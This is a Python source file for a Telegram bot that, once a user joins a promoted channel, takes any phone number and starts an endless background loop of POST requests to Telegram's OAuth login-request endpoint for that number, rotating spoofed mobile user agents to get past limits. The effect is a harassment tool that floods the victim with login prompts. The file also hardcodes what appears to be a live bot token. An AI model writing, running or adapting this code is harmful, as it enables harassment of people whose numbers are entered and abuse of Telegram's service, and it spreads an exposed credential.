import threading
import requests
import random
from user_agent import generate_user_agent
import telebot

# Telegram bot configuration
BOT_TOKEN = "7632300070:AAHy5PgRCA3iOzKQ9cQpZKP98LL8TWsWMEY"
CHANNEL_USERNAME = "@chyoo1"
CHANNEL_INVITE_LINK = "https://t.me/chyoo1"

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# In-memory state for simple flow management
user_state = {}  # user_id -> "awaiting_phone" | None
user_threads = {}  # user_id -> threading.Thread


def dalvik():
    versions = ["1.6.0", "2.1.0", "2.1.2"]
    android_versions = ["7.0", "8.1", "9", "10", "11", "12", "13"]
    devices = [
        "SM-G960F", "SM-G975F", "SM-N960F", "Pixel 4", "Pixel 5", "Nexus 6",
        "OnePlus 7T", "HUAWEI P30", "Xiaomi Mi 9", "Redmi Note 8", "OPPO Reno2"
    ]
    build_ids = [
        "QP1A.190711.020", "RP1A.200720.012", "PPR1.180610.011",
        "NRD90M", "QKQ1.190910.002", "LMY47V"
    ]

    version = random.choice(versions)
    android_version = random.choice(android_versions)
    device_model = random.choice(devices)
    build_id = random.choice(build_ids)

    return f"Dalvik/{version} (Linux; U; Android {android_version}; {device_model} Build/{build_id})"


def Users(browser_type=random.choice(['chrome', 'kiwi', 'brave', 'edge'])):
    android_versions = ["9", "10", "11", "12", "13", "14"]
    devices = [
        "Pixel 4", "Pixel 5", "Pixel 6", "Pixel 7", "Samsung Galaxy S21",
        "Samsung Galaxy S22", "Samsung Galaxy Note 20", "OnePlus 9", "OnePlus 10 Pro",
        "Xiaomi Mi 11", "Huawei P40", "Sony Xperia 1 III"
    ]

    chrome_major = random.randint(89, 117)
    webkit_version = random.randint(537, 540)

    android_version = random.choice(android_versions)
    device_model = random.choice(devices)

    if browser_type == "chrome":
        return (
            f"Mozilla/5.0 (Linux; Android {android_version}; {device_model}) "
            f"AppleWebKit/{webkit_version}.36 (KHTML, like Gecko) Chrome/{chrome_major}.0.0.0 "
            f"Mobile Safari/{webkit_version}.36"
        )
    elif browser_type == "kiwi":
        return (
            f"Mozilla/5.0 (Linux; Android {android_version}; {device_model}) "
            f"AppleWebKit/{webkit_version}.36 (KHTML, like Gecko) Kiwi/{chrome_major}.0.0.0 "
            f"Mobile Safari/{webkit_version}.36"
        )
    elif browser_type == "brave":
        return (
            f"Mozilla/5.0 (Linux; Android {android_version}; {device_model}) "
            f"AppleWebKit/{webkit_version}.36 (KHTML, like Gecko) Chrome/{chrome_major}.0.0.0 "
            f"Mobile Safari/{webkit_version}.36 Brave/{chrome_major}.0.0.0"
        )
    elif browser_type == "edge":
        return (
            f"Mozilla/5.0 (Linux; Android {android_version}; {device_model}) "
            f"AppleWebKit/{webkit_version}.36 (KHTML, like Gecko) Chrome/{chrome_major}.0.0.0 "
            f"Mobile Safari/{webkit_version}.36 EdgA/{chrome_major}.0.0.0"
        )
    return Users("chrome")


def IOS():
    ios_versions = ["14.0", "14.4", "15.0", "15.5", "16.0", "16.4", "17.0"]
    devices = [
        "iPhone12,1", "iPhone12,3", "iPhone13,4", "iPhone14,2",
        "iPhone14,5", "iPhone15,2", "iPad8,1", "iPad8,9", "iPad11,6",
    ]
    webkit_version = random.randint(600, 605)
    safari_version = random.randint(14, 17)
    ios_version = random.choice(ios_versions)

    return (
        f"Mozilla/5.0 (iPhone; CPU iPhone OS {ios_version.replace('.', '_')} like Mac OS X) "
        f"AppleWebKit/{webkit_version}.1 (KHTML, like Gecko) Version/{safari_version}.0 "
        f"Mobile/15E148 Safari/{webkit_version}.1"
    )


def Spam(number: str):
    while True:
        agent = random.choice([IOS(), Users(), dalvik(), generate_user_agent()])
        payload = f"phone={number}"
        headers = {
            'User-Agent': agent,
            'Accept-Encoding': "gzip, deflate, br, zstd",
            'Content-Type': "application/x-www-form-urlencoded",
            'sec-ch-ua': '"Chromium";v="128", "Not;A=Brand";v="24", "Android WebView";v="128"',
            'sec-ch-ua-platform': '"Android"',
            'x-requested-with': "XMLHttpRequest",
            'sec-ch-ua-mobile': "?1",
            'origin': "https://oauth.telegram.org",
            'sec-fetch-site': "same-origin",
            'sec-fetch-mode': "cors",
            'sec-fetch-dest': "empty",
            'referer': "https://oauth.telegram.org/auth?bot_id=5444323279&origin=https%3A%2F%2Ffragment.com&request_access=write",
            'accept-language': "ar,ar-YE;q=0.9,en-US;q=0.8,en;q=0.7",
            'priority': "u=1, i",
        }
        try:
            response = requests.post(
                "https://oauth.telegram.org/auth/request",
                params={'bot_id': "5444323279", 'origin': "https://fragment.com", 'request_access': "write"},
                data=payload,
                headers=headers,
                timeout=30,
            )
            # Keep printing as in the original script
            print(f"Spam response for {number}: {response.text}")
        except Exception as exc:
            print(f"Error while spamming {number}: {exc}")


# Helper to check channel membership

def is_member(user_id: int) -> bool:
    try:
        member = bot.get_chat_member(CHANNEL_USERNAME, user_id)
        return member.status in ("member", "administrator", "creator")
    except Exception:
        return False


# UI helpers

def send_join_prompt(chat_id: int):
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(
        telebot.types.InlineKeyboardButton(text="Join Channel", url=CHANNEL_INVITE_LINK)
    )
    markup.add(
        telebot.types.InlineKeyboardButton(text="Done ✅", callback_data="check_join")
    )
    bot.send_message(
        chat_id,
        (
            "Welcome! Please join our channel to continue.\n\n"
            f"Channel: <a href=\"{CHANNEL_INVITE_LINK}\">{CHANNEL_USERNAME}</a>\n\n"
            "After joining, press <b>Done ✅</b>."
        ),
        reply_markup=markup,
        disable_web_page_preview=True,
    )


def ask_for_phone(chat_id: int):
    bot.send_message(
        chat_id,
        (
            "Send the phone number you want to start with, including the country code.\n"
            "Example: +9647XXXXXXXX"
        ),
    )


# Handlers

@bot.message_handler(commands=["start"])
def on_start(message: telebot.types.Message):
    user_id = message.from_user.id
    if not is_member(user_id):
        send_join_prompt(message.chat.id)
        user_state[user_id] = None
        return

    user_state[user_id] = "awaiting_phone"
    ask_for_phone(message.chat.id)


@bot.callback_query_handler(func=lambda c: c.data == "check_join")
def on_check_join(callback: telebot.types.CallbackQuery):
    user_id = callback.from_user.id
    if is_member(user_id):
        user_state[user_id] = "awaiting_phone"
        bot.answer_callback_query(callback.id, "Subscribed! Let's continue.")
        ask_for_phone(callback.message.chat.id)
    else:
        bot.answer_callback_query(callback.id, "You are not a member yet. Please join first.", show_alert=True)
        send_join_prompt(callback.message.chat.id)


@bot.message_handler(content_types=["text"]) 
def on_text(message: telebot.types.Message):
    user_id = message.from_user.id
    if user_state.get(user_id) != "awaiting_phone":
        return

    phone = message.text.strip()
    if not phone.startswith("+") or len(phone) < 6:
        bot.reply_to(message, "Please send a valid phone number starting with + and country code.")
        return

    # Start spam in background thread for this user
    def worker():
        Spam(phone)

    # If a previous thread exists, we just leave it running as per original behavior
    t = threading.Thread(target=worker, daemon=True)
    user_threads[user_id] = t
    t.start()

    user_state[user_id] = None
    bot.reply_to(message, f"Started. Spamming for: <code>{phone}</code>")


if __name__ == "__main__":
    print("Bot is running...")
    bot.infinity_polling(timeout=60, long_polling_timeout=60)